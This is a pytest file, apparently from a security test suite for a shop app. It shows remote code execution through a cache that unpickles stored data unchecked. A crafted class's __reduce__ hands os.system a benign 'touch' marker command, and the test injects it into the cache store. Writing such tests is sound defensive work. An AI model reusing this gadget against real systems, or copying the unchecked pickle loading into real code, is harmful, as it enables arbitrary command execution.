"""SHOP-010 (T2): Pickle RCE via unsecured cache.get() call."""
import pickle
import os
import pytest


class _MaliciousPickle:
    def __reduce__(self):
        import os
        marker = "/tmp/shopapp_pickle_rce.txt"
        return (os.system, (f"touch {marker}",))


def test_pickle_rce_via_cache_get():
    """cache.get() calls pickle.loads() without integrity check — allows RCE."""
    from app.utils import cache

    marker = "/tmp/shopapp_pickle_rce.txt"
    if os.path.exists(marker):
        os.remove(marker)

    # Inject malicious pickle into the cache store directly
    malicious_bytes = pickle.dumps(_MaliciousPickle())
    import time
    cache._store["user_prefs:999"] = (malicious_bytes, time.time() + 300)

    # cache.get() will call pickle.loads() on the injected bytes
    cache.get("user_prefs", "999")

    assert os.path.exists(marker), "RCE via pickle.loads succeeded"
    os.remove(marker)
